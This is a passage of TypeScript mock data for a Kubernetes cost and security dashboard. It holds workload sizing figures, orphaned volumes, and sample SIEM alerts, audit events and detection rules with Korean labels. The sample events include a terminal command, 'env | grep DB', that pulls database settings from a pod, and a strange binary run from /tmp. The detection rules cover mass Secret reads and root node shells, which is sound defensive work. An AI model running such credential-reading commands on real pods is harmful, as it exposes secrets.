    { namespace: "monitoring", kind: "StatefulSet", name: "prometheus", pods: 1, cpu: 2, memory: 8 * GI_, cpuUsed: 0.6, memoryUsed: 3.9 * GI_, cpuWant: 0.8, memoryWant: 4.5 * GI_, monthly: 61000, savings: 47000, under: false },
    { namespace: "ml", kind: "Deployment", name: "trainer-gpu", pods: 1, cpu: 2, memory: 4 * GI_, cpuUsed: 0.7, memoryUsed: 2.4 * GI_, cpuWant: 1, memoryWant: 3 * GI_, monthly: 43000, savings: 31800, under: false },
    { namespace: "search", kind: "StatefulSet", name: "opensearch", pods: 2, cpu: 1, memory: 4 * GI_, cpuUsed: 0.3, memoryUsed: 2.1 * GI_, cpuWant: 0.4, memoryWant: 2.6 * GI_, monthly: 58000, savings: 24600, under: false },
    { namespace: "shop", kind: "Deployment", name: "cart", pods: 2, cpu: 0.3, memory: 128 * 2 ** 20, cpuUsed: 0.3, memoryUsed: 470 * 2 ** 20, cpuWant: 0.3, memoryWant: 512 * 2 ** 20, monthly: 9800, savings: 0, under: true },
  ],
  namespaces: [
    { namespace: "monitoring", cpu: 182000, memory: 141000, storage: 14400, total: 337400, efficiency: 0.42 },
    { namespace: "ml", cpu: 160000, memory: 88000, storage: 12000, total: 260000, efficiency: 0.51 },
    { namespace: "search", cpu: 98000, memory: 104000, storage: 9600, total: 211600, efficiency: 0.55 },
    { namespace: "shop", cpu: 120000, memory: 62000, storage: 4800, total: 186800, efficiency: 0.71 },
  ],
  orphans: [
    { kind: "PersistentVolumeClaim", namespace: "ml", name: "data-minio-old", phase: "Bound", bytes: 20 * GI_, monthly: 2400 },
    { kind: "PersistentVolume", name: "pvc-1a2b3c", phase: "Released", bytes: 10 * GI_, monthly: 1200 },
  ],
  nodes: [{ name: "worker-2", cpuShare: 0.15, memoryShare: 0.18, pods: 6, monthly: 420000 }],
};

function siemAlerts(now: number) {
  const at = (min: number) => new Date(now - min * 60_000).toISOString();
  return [
    { id: 1, rule: "runtime-exec", key: "shop/web-7d9f-k8q", severity: "high" as const, title: "셸에서 낯선 바이너리 실행", status: "open" as const, firstAt: at(15), lastAt: at(14), count: 1, actor: "system:serviceaccount:shop/web", namespace: "shop" },
    { id: 2, rule: "denied-burst", key: "guest", severity: "medium" as const, title: "거부가 10분에 20번 넘음", status: "open" as const, firstAt: at(40), lastAt: at(20), count: 23, actor: "guest", namespace: "data" },
    { id: 3, rule: "new-ip-login", key: "mkim", severity: "low" as const, title: "처음 보는 IP 에서 로그인", status: "ack" as const, firstAt: at(1500), lastAt: at(1500), count: 1, actor: "mkim", handledBy: "admin", handledAt: at(1400) },
  ];
}

function siemEvents(now: number) {
  const at = (min: number) => new Date(now - min * 60_000).toISOString();
  const ev = (seq: number, min: number, p: Record<string, unknown>) => ({ seq, at: at(min), source: "kubescope", ref: `audit:${seq}`, category: "access", action: "", actor: "admin", actorKind: "user", outcome: "allowed", severity: "info", summary: "", detail: {}, ...p });
  return [
    ev(5012, 14, { source: "k8s-event", ref: "event:1", category: "runtime", action: "runtime.exec", actor: "system:serviceaccount:shop/web", actorKind: "serviceaccount", namespace: "shop", kind: "Pod", name: "web-7d9f-k8q", severity: "high", summary: "/tmp/.x 실행 (셸에서 낯선 바이너리)" }),
    ev(5011, 20, { category: "access", action: "pod.exec", actor: "guest", namespace: "data", kind: "Pod", name: "etl-0", outcome: "denied", severity: "medium", sourceIp: "10.0.4.21", summary: "터미널 열기 거부 (권한 없음)" }),
    ev(5010, 31, { category: "exec", action: "pod.exec.command", actor: "dev", namespace: "shop", kind: "Pod", name: "cart-7c9f8d6b5-x2k4q", summary: "env | grep DB" }),
    ev(5009, 48, { source: "k8s-audit", ref: "k8s-audit:88", category: "read", action: "secrets.get", actor: "system:serviceaccount:argocd/argocd-server", actorKind: "serviceaccount", namespace: "argocd", kind: "secrets", name: "repo-creds", severity: "low", summary: "Secret 읽기" }),
    ev(5008, 75, { category: "change", action: "rbac.binding.create", actor: "admin", namespace: "payments", kind: "RoleBinding", name: "dev-edit", severity: "medium", summary: "dev 에 payments 편집 권한" }),
    ev(5007, 1500, { category: "auth", action: "login", actor: "mkim", sourceIp: "203.0.113.7", severity: "low", summary: "처음 보는 IP 에서 로그인" }),
  ];
}

function auditSummary(now: number, fromText: string) {
  const from = Date.parse(fromText) || now - 7 * 86_400_000;
  const day = now - from > 25 * 3_600_000;
  const step = day ? 86_400_000 : 3_600_000;
  const n = Math.ceil((now - from) / step);
  const buckets = Array.from({ length: n }, (_, i) => {
    const total = Math.round(20 + 30 * Math.abs(Math.sin(i * 1.7)) + (i % 7 === 3 ? 40 : 0));
    return { at: new Date(from + i * step).toISOString(), total, denied: i % 5 === 2 ? 3 : i % 3 === 0 ? 1 : 0 };
  });
  const total = buckets.reduce((a, b) => a + b.total, 0);
  const denied = buckets.reduce((a, b) => a + b.denied, 0);
  const share = (p: number) => Math.round(total * p);
  const at = (m: number) => new Date(now - m * 60_000).toISOString();
  const e = (seq: number, m: number, actorId: string, actor: string, action: string, target: string, outcome: string, detail: Record<string, unknown> = {}, reason = "") =>
    ({ seq, at: at(m), actorId, actor, actorLogin: actorId.replace("u-", ""), actorNow: actor, action, target, outcome, detail, reason });
  const notable = [
    e(9005, 12, "u-park", "박지후", "grant.create", "payments-admin", "denied", { recipient: "u-park" }, "forbidden"),
    e(9004, 95, "u-kim", "김서연", "node.shell", "worker-1", "allowed", { kind: "Node", name: "worker-1", phase: "started", session: "a1b2", request: "r-7", approvedBy: "admin" }),
    e(9003, 300, "root", "관리자", "siem.rule.create", "custom-7a1f", "allowed", { title: "결제 네임스페이스 터미널" }),
    e(9002, 1300, "u-lee", "이도윤", "resource.delete", "shop/old-cron", "allowed", { kind: "CronJob", namespace: "shop", name: "old-cron", phase: "done" }),
  ];
  return {
    from: new Date(from).toISOString(), bucketSeconds: step / 1000, total, denied, people: 5,
    types: [
      { key: "chatbot", total: share(0.22), denied: 0 },
      { key: "button", total: share(0.06), denied: 1 },
      { key: "mcp", total: share(0.18), denied: 2 },
      { key: "access", total: share(0.05), denied: Math.min(denied, 4) },
      { key: "session", total: share(0.1), denied: 3 },
      { key: "resource", total: share(0.3), denied: 2 },
      { key: "terminal", total: share(0.2), denied: 1 },
      { key: "channel", total: share(0.02), denied: 0 },
    ],
    buckets,
    actors: [
      { id: "u-kim", name: "김서연", login: "kim", total: share(0.35), denied: 2, last: new Date(now - 600_000).toISOString() },
      { id: "u-lee", name: "이도윤", login: "lee", total: share(0.24), denied: 0, last: new Date(now - 3_600_000).toISOString() },
      { id: "u-park", name: "박지후", login: "park", total: share(0.12), denied: 5, last: new Date(now - 7_200_000).toISOString() },
      { id: "root", name: "관리자", login: "root", total: share(0.08), denied: 0, last: new Date(now - 86_400_000).toISOString() },
    ],
    notable,
  };
}

function siemRules() {
  const r = (id: string, title: string, description: string, severity: string, threshold: number, windowSeconds: number, recent: number, extra: Record<string, unknown> = {}) =>
    ({ id, title, description, severity, threshold, windowSeconds, enabled: true, recent, ...extra });
  return [
    r("login-failures", "로그인 실패 반복", "같은 IP(없으면 계정)의 로그인 실패가 10분에 5번 이상", "high", 3, 600, 2,
      { changed: true, base: { threshold: 5, windowSeconds: 600, severity: "high" }, updatedBy: "root", updatedAt: new Date(Date.now() - 3_600_000).toISOString() }),
    r("denied-burst", "권한 밖 시도 반복", "같은 사람이나 서비스 계정의 거부가 5분에 10번 이상", "medium", 10, 300, 1),
    r("secret-reads", "Secret 대량 읽기", "같은 사람이 10분에 Secret 을 20번 이상 읽음", "high", 20, 600, 0),
    r("node-shell", "노드 셸", "노드의 root 셸을 엶", "high", 1, 60, 3),
    r("terminal-flagged", "터미널 이상 판단", "터미널에서 친 명령이 평소와 다르거나 위험하다고 판단함", "", 1, 60, 1),
    { ...r("off-hours-change", "업무 시간 밖 바꿈", "밤 10시부터 아침 7시 사이에 사람이 바꿈 (서버 시간대)", "low", 1, 60, 0), enabled: false },
    r("custom-7a1f", "결제 네임스페이스 터미널", "payments 에서 사람이 터미널을 엶", "high", 1, 300, 1, {
      custom: true, updatedBy: "root", updatedAt: new Date(Date.now() - 86_400_000).toISOString(),
      def: { title: "결제 네임스페이스 터미널", description: "payments 에서 사람이 터미널을 엶", actions: ["pod.exec*"], namespaces: ["payments"], actorKinds: ["user"], outcomes: ["allowed"], groupBy: "actor" },
    }),
  ];
}
